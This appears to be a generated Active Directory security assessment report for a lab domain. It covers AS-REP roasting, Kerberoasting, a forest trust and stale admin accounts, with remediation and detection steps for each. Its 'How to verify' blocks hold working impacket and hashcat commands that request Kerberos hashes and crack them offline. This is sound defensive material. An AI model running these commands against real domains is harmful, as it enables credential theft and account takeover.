### [HIGH] AS-REP roastable: DALIA.ELSAYED@LUXOR.LAB
*Score 56* · confidence HIGH · T1558.004

**Affected:** `DALIA.ELSAYED@LUXOR.LAB`

**Evidence (1):**
- `DALIA.ELSAYED@LUXOR.LAB` — DONT_REQ_PREAUTH=true (bloodhound)

Account has DONT_REQUIRE_PREAUTH set, so its AS-REP can be requested without credentials and cracked offline.

**Why it is critical:** If DALIA.ELSAYED is compromised, it reaches Tier-0 in 4 steps.

**Effort: Low** · **Quick Win #4**. Turn Kerberos pre-authentication back on for one account.

**What to do:**
- Enable Kerberos pre-authentication: clear 'Do not require Kerberos preauthentication' (DONT_REQ_PREAUTH) on the account.
- If the flag is required for a legacy app, enforce a long random password and restrict the account's privileges.

**How to verify:**
```bash
impacket-GetNPUsers LUXOR.LAB/DALIA.ELSAYED@LUXOR.LAB -no-pass -dc-ip DC_IP -format hashcat -outputfile asrep.hash
hashcat -m 18200 asrep.hash wordlist.txt -r rules/best64.rule
```

**Source:** bloodhound | DALIA.ELSAYED@LUXOR.LAB | S-1-5-21-3141592653-2718281828-1618033988-1165 · confidence HIGH

**Detection:**
- Event 4768 (TGT requested) with Pre-Authentication Type 0.
- AS-REQ for preauth-disabled accounts from hosts that do not normally use them.

### [HIGH] Kerberoastable account: SVC-REPORTS@LUXOR.LAB
*Score 52* · confidence HIGH · T1558.003

**Affected:** `SVC-REPORTS@LUXOR.LAB`

**Evidence (2):**
- `SVC-REPORTS@LUXOR.LAB` — hasSPN=true (bloodhound)
- `SVC-REPORTS@LUXOR.LAB` — SPN: HTTP/reports.luxor.lab (bloodhound)

Service account exposes an SPN, so any authenticated user can request a TGS and crack it offline. Prioritise if the cleartext grants onward access. SPNs: HTTP/reports.luxor.lab

**Why it is critical:** If SVC-REPORTS is compromised, it reaches Tier-0 in 3 steps.

**Effort: Medium**. Rotate the service account to a long random password or a gMSA; the app must be updated. May break the service, test first.

**What to do:**
- Move services to group Managed Service Accounts (gMSA) so passwords are 120+ random characters and rotate automatically.
- Give any remaining service accounts a random password of 25+ characters.
- Enforce AES-only Kerberos encryption (msDS-SupportedEncryptionTypes) and disable RC4 so tickets are far harder to crack.
- Remove service accounts from privileged groups; never put an SPN on a Tier-0 account.

**How to verify:**
```bash
impacket-GetUserSPNs LUXOR.LAB/USER:PASS -dc-ip DC_IP -request -outputfile kerb.hash
hashcat -m 13100 kerb.hash wordlist.txt -r rules/best64.rule
```

**Source:** bloodhound | SVC-REPORTS@LUXOR.LAB | S-1-5-21-3141592653-2718281828-1618033988-1585 · confidence HIGH

**Detection:**
- Event 4769 (Kerberos service ticket requested) with Ticket Encryption Type 0x17 (RC4) for a service account.
- A single account requesting TGS tickets for many SPNs in a short window.
- Deploy a honeypot account with an SPN and alert on any 4769 for it.

### [HIGH] Kerberoastable account: SVC-WEB@LUXOR.LAB
*Score 52* · confidence HIGH · T1558.003

**Affected:** `SVC-WEB@LUXOR.LAB`

**Evidence (2):**
- `SVC-WEB@LUXOR.LAB` — hasSPN=true (bloodhound)
- `SVC-WEB@LUXOR.LAB` — SPN: HTTP/intranet.luxor.lab (bloodhound)

Service account exposes an SPN, so any authenticated user can request a TGS and crack it offline. Prioritise if the cleartext grants onward access. SPNs: HTTP/intranet.luxor.lab

**Why it is critical:** If SVC-WEB is compromised, no route to Tier-0 was found in the data; the risk is the account itself.

**Effort: Medium**. Rotate the service account to a long random password or a gMSA; the app must be updated. May break the service, test first.

**What to do:**
- Move services to group Managed Service Accounts (gMSA) so passwords are 120+ random characters and rotate automatically.
- Give any remaining service accounts a random password of 25+ characters.
- Enforce AES-only Kerberos encryption (msDS-SupportedEncryptionTypes) and disable RC4 so tickets are far harder to crack.
- Remove service accounts from privileged groups; never put an SPN on a Tier-0 account.

**How to verify:**
```bash
impacket-GetUserSPNs LUXOR.LAB/USER:PASS -dc-ip DC_IP -request -outputfile kerb.hash
hashcat -m 13100 kerb.hash wordlist.txt -r rules/best64.rule
```

**Source:** bloodhound | SVC-WEB@LUXOR.LAB | S-1-5-21-3141592653-2718281828-1618033988-1586 · confidence HIGH

**Detection:**
- Event 4769 (Kerberos service ticket requested) with Ticket Encryption Type 0x17 (RC4) for a service account.
- A single account requesting TGS tickets for many SPNs in a short window.
- Deploy a honeypot account with an SPN and alert on any 4769 for it.

### [HIGH] Domain trust: LUXOR.LAB ↔ THEBES.LAB
*Score 45* · confidence MEDIUM · T1482 T1134.005

**Affected:** `THEBES.LAB`

**Evidence (1):**
- `THEBES.LAB` — direction=Bidirectional, type=Forest, transitive=True (bloodhound)

Trust to 'THEBES.LAB' (direction=Bidirectional, type=Forest, transitive=True). Bidirectional forest trust: SID history / cross-forest Kerberoasting may extend compromise across the boundary.

**Why it is critical:** Not a step in the attack graph. Trust to 'THEBES.LAB' (direction=Bidirectional, type=Forest, transitive=True).

**Effort: High**. Trust changes affect every user and app that crosses the trust.

**What to do:**
- Enable SID filtering (quarantine) on external and forest trusts.
- Use Selective Authentication on forest trusts.
- Remove trusts that are no longer required and review trust direction.

**How to verify:**
```bash
impacket-GetUserSPNs -target-domain THEBES.LAB LUXOR.LAB/USER:PASS -dc-ip DC_IP -request
```

**Source:** bloodhound | THEBES.LAB · confidence MEDIUM

**Detection:**
- Event 4675 (SIDs were filtered) and cross-realm 4769 requests from unusual principals.

### [MEDIUM] Stale privileged account: SVC-SCCM@LUXOR.LAB
*Score 20* · confidence MEDIUM · T1078.002

**Affected:** `SVC-SCCM@LUXOR.LAB`

**Evidence (2):**
- `SVC-SCCM@LUXOR.LAB` — adminCount=1 (bloodhound)
- `SVC-SCCM@LUXOR.LAB` — pwdNeverExpires=true (bloodhound)

Privileged account 'SVC-SCCM@LUXOR.LAB': password never expires. Lingering Tier-0 accounts widen the attack surface and are prime spraying / re-enable targets.

**Why it is critical:** SVC-SCCM is itself Tier-0: whoever takes it over is already there.

**Effort: Low**. Disable or remove an account no one uses.

**What to do:**
- Disable or delete privileged accounts that are no longer used.
- After removing an account from protected groups, clear adminCount and restore ACL inheritance.
- Remove 'password never expires' from administrative accounts and run periodic access reviews.

**How to verify:**
```bash
# review necessity; if unused, disable and strip group membership
```

**Source:** bloodhound | SVC-SCCM@LUXOR.LAB | S-1-5-21-3141592653-2718281828-1618033988-1102 · confidence MEDIUM

**Detection:**
- Event 4722 (account enabled) for a dormant privileged account.
- Logons by privileged accounts that have been inactive for a long period.

### [LOW] Stale privileged account: ADM-OLD@LUXOR.LAB
*Score 10* · confidence MEDIUM · T1078.002

**Affected:** `ADM-OLD@LUXOR.LAB`

**Evidence (2):**
- `ADM-OLD@LUXOR.LAB` — adminCount=1 (bloodhound)
- `ADM-OLD@LUXOR.LAB` — enabled=false (bloodhound)

Privileged account 'ADM-OLD@LUXOR.LAB': disabled but still admin-flagged (adminCount=1). Lingering Tier-0 accounts widen the attack surface and are prime spraying / re-enable targets.

**Why it is critical:** ADM-OLD is itself Tier-0: whoever takes it over is already there.

**Effort: Low**. Disable or remove an account no one uses.

**What to do:**
- Disable or delete privileged accounts that are no longer used.
- After removing an account from protected groups, clear adminCount and restore ACL inheritance.
- Remove 'password never expires' from administrative accounts and run periodic access reviews.

**How to verify:**
```bash
# review necessity; if unused, disable and strip group membership
```

**Source:** bloodhound | ADM-OLD@LUXOR.LAB | S-1-5-21-3141592653-2718281828-1618033988-1103 · confidence MEDIUM

**Detection:**
- Event 4722 (account enabled) for a dormant privileged account.
- Logons by privileged accounts that have been inactive for a long period.

---
*Generated by HorusEye v3.0 — authorized security testing only.*